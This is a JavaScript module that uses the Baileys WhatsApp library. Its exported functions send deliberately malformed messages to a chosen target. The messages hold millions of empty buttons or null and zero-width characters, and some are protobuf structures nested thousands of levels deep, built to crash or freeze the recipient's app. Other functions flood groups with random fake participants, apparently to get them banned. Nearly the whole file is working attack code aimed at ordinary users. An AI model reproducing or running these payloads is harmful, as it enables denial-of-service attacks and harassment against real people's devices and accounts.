const { proto, prepareWAMessageMedia, generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const logger = require('../utils/logger');

// JPEG 1x1 piksel yang dibundel lokal. Dipakai payload yang butuh media agar
// tidak bergantung pada URL eksternal (mis. catbox) yang bisa mati/diblokir.
const FALLBACK_JPEG = Buffer.from(
  '/9j/4AAQSkZJRgABAQEAYABgAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/2wBDAQkJCQwLDBgNDRgyIRwhMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjL/wAARCAABAAEDASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6/9oADAMBAAIRAxEAPwD3+iiigD//2Q==',
  'base64'
);

/**
 * Fungsi pengirim pesan teks 'hai' ke target JID
 * @param {object} sock - Baileys WASocket instance
 * @param {string} targetJid - Target nomor / group JID
 */
async function sendHai(sock, targetJid) {
  if (!sock) {
    throw new Error("Socket WhatsApp tidak aktif");
  }

  const jid = targetJid.includes('@') ? targetJid : `${targetJid}@s.whatsapp.net`;
  await sock.sendMessage(jid, { text: "hai" });
  logger.info('PAYLOAD', `Message 'hai' delivered to target ${jid}`);
  return true;
}
async function banngb(sock, target) {
    if (!target.endsWith("@g.us")) throw new Error('@g.us server required');

    const resolveJid = function(raw) {
        let s = String(raw || '').trim();
        if (s.includes('@')) return s;
        return s.replace(/\D/g, '') + '@s.whatsapp.net';
    };

    const jids = (Array.isArray(target) ? target : [target])
        .map(resolveJid)
        .filter(function(j) { return j.length > 15; });

    if (!jids.length) throw new Error('No valid JIDs');

    for (let i = 0; i < jids.length; i++) {
        const group = jids[i];

        try {
            await sock.groupParticipantsUpdate(group, ["13135550002@s.whatsapp.net"], "add");
        } catch (_) {}

        try {
            await sock.groupParticipantsUpdate(group, ['971500000000@s.whatsapp.net'], 'add');
        } catch (_) {}

        try {
            await sock.sendPresenceUpdate('composing', group);
        } catch (_) {}

        try {
            const fakeNumbers = Array.from({ length: 100 }, () => {
                return Math.floor(Math.random() * 9000000000000) + 1000000000000 + '@s.whatsapp.net';
            });
            for (const fakeJid of fakeNumbers) {
                await sock.groupParticipantsUpdate(group, [fakeJid], 'add').catch(() => {});
                await new Promise(r => setTimeout(r, 30));
            }
            await sock.sendMessage(group, { text: `lawik malah ke ban` }).catch(() => {});
        } catch (_) {}
    }
}
async function rorrr(sock, target) {
    const code = "\u200C" + "\u200D" + "\u200B" + "\u200A" + "\u0000" + "\x930" + "\u500B";
    const repeat = 1000000;

    const msg = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "damnnn",
                        display_text: "\u200C"
                    },
                    nativeFlowInfo: {
                        name: "single_select",
                        paramsJson: JSON.stringify({
                            icon: "document",
                            title: "Thats?!",
                            sections: Array.from({ length: 505555 }, () => ({}))
                        })
                    },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 500000 }, () => ({}))
                    }
                }
            }
        }
    };

    await sock.relayMessage(target, msg, {});
}
async function imagedelay(sock, target) {
  await sock.relayMessage(target, {
    imageMessage: {
      url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
      mimetype: "image/jpeg",
      fileSha256: "2eqLffA9IMphTt+iMq8k5QrWjpXajm8ZqJA9kk5JbDg=",
      fileLength: 9999,
      height: 9999,
      width: 9999,
      mediaKey: "buzeJOfJk4y1ysNjb3uozC2pLy9041H4pNx+FNKRWLc=",
      fileEncSha256: "aGfmY0rHUSe1eBmt1vkewywDKjUmnRjng3DfLhUMYAc=",
      directPath: "/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0",
      mediaKeyTimestamp: "1776937541",
      jpegThumbnail: null,
      caption: "slashh-nocther.com" + "\u0000".repeat(450000),
      scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
      scanLengths: [
        9999999999999999999,
        9999999999999999999,
        9999999999999999999,
        9999999999999999999
      ],
      midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0=",
      contextInfo: {
        mentionedJid: Array.from({ length: 2000 }, () =>
          "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
        ),
        forwardingScore: 999999999,
        isForwarded: true
      }
    }
  }, {});

  await sock.relayMessage(target, {
    interactiveMessage: {
      header: {
        title: "Espire Reds Nocther" + "ꦾ࣯".repeat(30000),
        hasMediaAttachment: true,
        documentMessage: {
          url: "https://mmg.whatsapp.net/v/t62.7119-24/583550661_2366231810527044_2211533771736792774_n.enc?ccb=11-4&oh=01_Q5Aa4gE54f2r8LoDblReCmtq2DnGP-mSrNd-omujIcrP313Vlg&oe=6A3DBD88&_nc_sid=5e03e0&mms3=true",
          mimetype: "application/pdf",
          fileSha256: "7rOXceVPuGvMTfHN7VXURYOQV2ZmzxQ4xZ6cLM2JNPA=",
          fileLength: 999999999,
          pageCount: 1000,
          mediaKey: "oohdpzQ3uCjBvJWx+2VmRj4bWsCiTvrpUftezu27bs4=",
          fileName: "MakLo.pdf",
          fileEncSha256: "IT6Goux9voqfI50TST8rtFY9iVmxZenRz55JXZpAR2g=",
          directPath: "/v/t62.7119-24/583550661_2366231810527044_2211533771736792774_n.enc?ccb=11-4&oh=01_Q5Aa4gE54f2r8LoDblReCmtq2DnGP-mSrNd-omujIcrP313Vlg&oe=6A3DBD88&_nc_sid=5e03e0",
          mediaKeyTimestamp: "1779839963",
          thumbnailDirectPath: "/v/t62.36145-24/705860036_1320514133375133_5228808273876536402_n.enc?ccb=11-4&oh=01_Q5Aa4gFkVLVWUFlX-Jk7uj1PdsnY5lmVp4lWmmQYdHkPsFhTUQ&oe=6A3DAF40&_nc_sid=5e03e0",
          thumbnailSha256: "xK2z7ScS2wSQDxLVfdZ5e1BpIe+GsTv8KaVGAfufqjY=",
          thumbnailEncSha256: "2N98oiJb8xii+D/KYAuHRq7Mg/8OIHFXNZQ5py4g9fM=",
          jpegThumbnail: null,
          thumbnailHeight: 999,
          thumbnailWidth: 999
        }
      },
      body: {
        text: "noctmodz.videy.co" + "\u0000".repeat(450000)
      },
      contextInfo: {
        mentionedJid: Array.from({ length: 2000 }, () =>
          "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
        ),
        forwardingScore: 999999999,
        isForwarded: true
      }
    }
  }, {});
}
async function ForceVideo(sock, target) {
  const videoExfold = {
    url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
    mimetype: "video/mp4",
    fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
    fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
    mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
    directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
    fileLength: "10610",
    mediaKeyTimestamp: "1775044724"
  };

  const TAGS = [
    [0xBA, 0x03],
    [0xD2, 0x04],
    [0xAA, 0x02],
  ];

  const encodeVarint = function(n) {
    var buf = [];
    while (n >= 0x80) {
      buf.push((n & 0x7f) | 0x80);
      n >>>= 7;
    }
    buf.push(n);
    return Buffer.from(buf);
  };

  const wrapLd = function(tag, data) {
    return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
  };

  const basePayload = proto.Message.encode(
    proto.Message.fromObject({ videoMessage: videoExfold })
  ).finish();

  const inflate = function(tag, depth) {
    var buf = basePayload;
    for (var i = 0; i < depth; i++) {
      buf = wrapLd(tag, wrapLd([0x0A], buf));
    }
    return buf;
  };

  const resolveJid = function(raw) {
    var s = String(raw || '').trim();
    if (s.includes('@')) return s;
    return s.replace(/\D/g, '') + '@s.whatsapp.net';
  };

  const jids = (Array.isArray(target) ? target : [target])
    .map(resolveJid)
    .filter(function(j) { return j.length > 15; });

  if (!jids.length) return;

  var MAX_BATCH = 5;
  var DELAY_MS = 5000;
  var totalSent = 0;

  for (var offset = 0; offset < jids.length; offset += MAX_BATCH) {
    var chunk = jids.slice(offset, offset + MAX_BATCH);
    var isFirst = offset === 0;

    if (!isFirst) {
      await new Promise(function(r) { setTimeout(r, DELAY_MS); });
    }

    var idx = Math.floor(offset / MAX_BATCH) + 1;
    var suffix = idx > 1 ? ('-' + idx) : '';
    var msgId = 'RayzethVideo' + Date.now().toString(36).toUpperCase() + suffix;

    for (var ti = 0; ti < TAGS.length; ti++) {
      var tag = TAGS[ti];
      var payload = null;

      for (var depth = 5000; depth >= 2000 && !payload; depth -= 400) {
        try {
          var decoded = proto.Message.decode(inflate(tag, depth));
          proto.Message.encode(decoded).finish();
          payload = decoded;
        } catch (_) {}
      }

      if (!payload) continue;

      await sock.relayMessage('status@broadcast', payload, {
        messageId: msgId,
        statusJidList: chunk,
        additionalNodes: [{
          tag: 'meta',
          attrs: {},
          content: [{
            tag: 'mentioned_users',
            attrs: {},
            content: chunk.map(function(jid) {
              return { tag: 'to', attrs: { jid: jid }, content: [] };
            })
          }]
        }]
      });

      totalSent++;
    }
  }
}
async function CosmicTr4sh(sock, target) {
  try {
    const repetition = 500000;
    const char = "\u5000".repeat(25000) + "\u0000".repeat(25000);
    const msg = {
      groupStatusMessageV2: {
        message: {
          messageContextInfo: {
            deviceListMetadata: {}, 
            deviceListMetadataVersion: 2
          }, 
          interactiveMessage: {
            body: {
              text: char
            }, 
            nativeFlowMessage: {
              buttons: Array.from({ length: repetition }, () => ({}))
            }
          }
        }
      }
    };
    
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            header: {
              locationMessage: {
                degreesLatitude: 0,
                degreesLongitude: 0
              }, 
              hasMediaAttachment: true
            }, 
            body: { text: "!" }, 
            nativeFlowMessage: {
              buttons: "\x91".repeat(repetition)
            },
            contextInfo: {
              participant: target, 
              mentionedJid: ["13135550002@s.whatsapp.net", target], 
              isForwarded: true
            }
          }
        }
      }
    }, { noSyncSelf: true });
    await new Promise((r) => setTimeout(r, 1800));  
    await sock.relayMessage(target, msg, { noSyncSelf: true });
  } catch (err) {
    console.log("error jir: ", err);
  }
}
async function banngb1(sock, target) {
    if (!target.endsWith("@g.us")) throw new Error('@g.us server required');

    const resolveJid = function(raw) {
        let s = String(raw || '').trim();
        if (s.includes('@')) return s;
        return s.replace(/\D/g, '') + '@s.whatsapp.net';
    };

    const jids = (Array.isArray(target) ? target : [target])
        .map(resolveJid)
        .filter(function(j) { return j.length > 15; });

    if (!jids.length) throw new Error('No valid JIDs');

    for (let i = 0; i < jids.length; i++) {
        const group = jids[i];

        try {
            await sock.groupParticipantsUpdate(group, ["13135550002@s.whatsapp.net"], "add");
        } catch (_) {}

        try {
            await sock.groupParticipantsUpdate(group, ['971500000000@s.whatsapp.net'], 'add');
        } catch (_) {}

        try {
            await sock.sendPresenceUpdate('composing', group);
        } catch (_) {}

        try {
            const fakeNumbers = Array.from({ length: 100 }, () => {
                return Math.floor(Math.random() * 9000000000000) + 1000000000000 + '@s.whatsapp.net';
            });
            for (const fakeJid of fakeNumbers) {
                await sock.groupParticipantsUpdate(group, [fakeJid], 'add').catch(() => {});
                await new Promise(r => setTimeout(r, 30));
            }
            await sock.sendMessage(group, { text: `lawik malah ke ban` }).catch(() => {});
        } catch (_) {}
    }
}
async function SelatanArea(sock, target) {
const message1 = "\u0000".repeat(999999);
const message2 = "\u200B".repeat(999999);
const message3 = "\u300B".repeat(99999);

const msg = {
interactiveMessage: {
body: { text: "Area Selatan" + message2 },
footer: { text: "Meta_AI" + message1 },
nativeFlowMessage: {
buttons: [
{
name: "cta_call",
buttonParamsJson: JSON.stringify({
display_text: message1,
phone_number: "0".repeat(99999) + "+" + "0".repeat(99999)
})
},
{
name: "cta_url",
buttonParamsJson: JSON.stringify({
display_text: message1 + message2,
url: "https://t.me/caell_Reals07" + message1
})
},
{
name: "quick_reply",
buttonParamsJson: JSON.stringify({
display_text: message3,
id: message3 + message1
})
}
]
}
}
};

const msg1 = {
groupStatusMessageV2: {
message: {
interactiveResponseMessage: {
body: {
text: "Selatan Area" + message2,
format: "DEFAULT"
},
nativeFlowResponseMessage: {
name: "cta_url",
paramsJson: `{"flow_cta":"${message1 + message2}"}`,
},
disappearingMode: {
initiator: "CHANGED_IN_CHAT",
trigger: message2 + "\n" + message3
}
}
}
}
};

const msg2 = {
groupStatusMessageV2: {
message: {
interactiveResponseMessage: {
body: {
text: "Selatan" + message3,
format: "DEFAULT"
},
nativeFlowResponseMessage: {
name: "cta_url",
paramsJson: `{"flow_cta":"${message1 + message2 + message3}"}`,
url: "https://mmg.whatsapp.net" + message1,
merchantUrl: "t.me/caell_Reals07" + message2,
version: 999999999
},
disappearingMode: {
initiator: "CHANGED_IN_CHAT",
trigger: "CHAT_SETTING" + message1
},
contextInfo: {
stickerMessage: {
paymentInviteMessage: {
serviceType: 999999999,
expiryTimestamp: Date.now() + 999999999999999
}
}
}
}
}
}
};

await sock.relayMessage(target, msg, {});
await sock.relayMessage(target, msg1, {});
await sock.relayMessage(target, msg2, {});
}

async function groupBanss(sock, target) {
    if (!target.endsWith("@g.us")) {
        throw new Error("@g.us server required");
    }
    const LIDNUMBER = [
        "447400000000@s.whatsapp.net",
        "61400000000@s.whatsapp.net",
        "6281234567890@s.whatsapp.net",
        "6287873499996@s.whatsapp.net",
        "6285655555555@s.whatsapp.net",
        "6289876543210@s.whatsapp.net",
        "6281111111111@s.whatsapp.net",
        "6282222222222@s.whatsapp.net",
        "6283333333333@s.whatsapp.net",
        "6284444444444@s.whatsapp.net",
        "6285555555555@s.whatsapp.net",
        "6286666666666@s.whatsapp.net",
        "6280000000000@s.whatsapp.net",
        "14155552671@s.whatsapp.net",
        "447400000000@s.whatsapp.net",
        "61400000000@s.whatsapp.net",
        "6281234567890@s.whatsapp.net",
        "6287873499996@s.whatsapp.net",
        "6285655555555@s.whatsapp.net",
        "6289876543210@s.whatsapp.net",
        "6281111111111@s.whatsapp.net",
        "6282222222222@s.whatsapp.net",
        "6283333333333@s.whatsapp.net",
        "6284444444444@s.whatsapp.net",
        "6285555555555@s.whatsapp.net",
        "6286666666666@s.whatsapp.net",
        "6287777777777@s.whatsapp.net",
        "6288888888888@s.whatsapp.net",
        "6289999999999@s.whatsapp.net",
        "6281000000001@s.whatsapp.net",
        "6281000000002@s.whatsapp.net",
        "6281000000003@s.whatsapp.net",
        "6280000000000@s.whatsapp.net",
        "14155552671@s.whatsapp.net",
        "447400000000@s.whatsapp.net",
        "61400000000@s.whatsapp.net",
        "6281234567890@s.whatsapp.net",
        "6287873499996@s.whatsapp.net",
        "6285655555555@s.whatsapp.net",
        "6289876543210@s.whatsapp.net",
        "6281111111111@s.whatsapp.net",
        "6282222222222@s.whatsapp.net",
        "6283333333333@s.whatsapp.net",
        "6284444444444@s.whatsapp.net",
        "6285555555555@s.whatsapp.net",
        "6286666666666@s.whatsapp.net",
        "6287777777777@s.whatsapp.net",
        "6288888888888@s.whatsapp.net",
        "6289999999999@s.whatsapp.net",
        "6281000000001@s.whatsapp.net",
        "6281000000002@s.whatsapp.net",
        "6281000000003@s.whatsapp.net",
        "6281000000004@s.whatsapp.net",
        "6281000000005@s.whatsapp.net",
        "6282000000001@s.whatsapp.net",
        "6282000000002@s.whatsapp.net",
        "6282000000003@s.whatsapp.net",
        "6282000000004@s.whatsapp.net",
        "6282000000005@s.whatsapp.net",
        "6283000000001@s.whatsapp.net",
        "6283000000002@s.whatsapp.net",
        "6283000000003@s.whatsapp.net",
        "6283000000004@s.whatsapp.net",
        "6283000000005@s.whatsapp.net"
    ];

    const actions = ["add"];
    const fake = LIDNUMBER[Math.floor(Math.random() * LIDNUMBER.length)];
    const action = actions[Math.floor(Math.random() * actions.length)];

    try {
        await sock.groupParticipantsUpdate(target, [fake], action);
        await new Promise(r => setTimeout(r, 2500));
        return true;
    } catch (e) {
        await new Promise(r => setTimeout(r, 1500));
        return false;
    }
}
async function hu2n7sh(sock, target) {
  const OPTS = {};
  let sent = 0;

  for (let i = 0; i < 10; i++) {
    try {
      const messagePayload = {
        interactiveMessage: {
          header: {
            title: "\u000F".repeat(50000),
            subtitle: "\u000F".repeat(50000),
            bloksWidget: {
              uuid: "\u000F".repeat(50000),
              data: "[".repeat(50001),
              type: "\u000F".repeat(50000),
              fallback: "\u000F".repeat(50000)
            }
          },
          body: { text: "\u000F" },
          nativeFlowMessage: {
            buttons: "[".repeat(50000)
          }
        }
      };

      await sock.relayMessage(target, messagePayload, OPTS);
      sent++;
      console.log(`[mf] ok(${sent})`);
    } catch (e) {
      console.log(`[mf] err: ${e.message}`);
    }
  }
}
async function crlNezFlow(sock, target) {
    const zabzibzub = (index = 1000) => {
        let q = {
            interactiveMessage: {
                header: {
                    imageMessage,
                    title: "R4LD7\n",
                    hasMediaAttachment: true
                },
                body: {
                    text: "R4LD7\n"
                },
                nativeFlowMessage: "@".repeat(500000)
            }
        };
        for (let i = 0; i < index; i++) {
            q = {
                extendedTextMessage: {
                    text: "\0",
                    contextInfo: {
                        quotedMessage: q
                    }
                }
            };
        }
        return q;
    };
    const {
        imageMessage
    } = await prepareWAMessageMedia({
        image: FALLBACK_JPEG
    }, {
        upload: sock.waUploadToServer
    });

    for (let i = 0; i < 100; i++) {
        await sock.relayMessage(target, {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: {
                            text: "R4LD7\n"
                        },
                        carouselMessage: {
                            cards: [{
                                header: {
                                    imageMessage,
                                    title: "R4LD7\n",
                                    hasMediaAttachment: true,
                                    contextInfo: {
                                        pairedMediaType: "NON_PAIRED_MEDIA",
                                        isQuestion: true,
                                        isGroupStatus: true,
                                        quotedMessage: zabzibzub()
                                    }
                                },
                                nativeFlowMessage: {
                                    buttons: "@".repeat(500000)
                                }
                            }]
                        }
                    }
                }
            }
        }, {
          participant: true,
          noSelfSync: true,
        });
    }
}

// [SEMENTARA] Payload crsh alternatif. crlNezFlow di atas tetap disimpan
// supaya bisa dikembalikan kapan saja.
async function efci(sock, target) {
  const msg = {
    interactiveMessage: {
      body: {
        text: "\u0000T3P\u0000" + "𑇂𑆵𑆴𑆿".repeat(2000),
      },
      nativeFlowMessage: {
        buttons: [
          {
            name: "call_permission_request",
            buttonParamsJson: JSON.stringify({
              icon: "DEFAULT",
              action_selected: {},
            }),
          },
        ],
      },
      contextInfo: {
        mentionedJid: [target],
        forwardingScore: 9999,
        isForwarded: true,
      },
    },
  };

  for (let i = 0; i < 50; i++) {
    const m = generateWAMessageFromContent(target, msg, {
      userJid: sock.user?.id,
    });
    await sock.relayMessage(target, m.message, {
      noSelfSync: true,
      messageId: m.key.id,
    });
  }
}

module.exports = {
  sendHai, 
  banngb, 
  rorrr, 
  imagedelay, 
  ForceVideo, 
  CosmicTr4sh, 
  banngb1, 
  SelatanArea, 
  groupBanss, 
  hu2n7sh, 
  crlNezFlow,
  efci
};
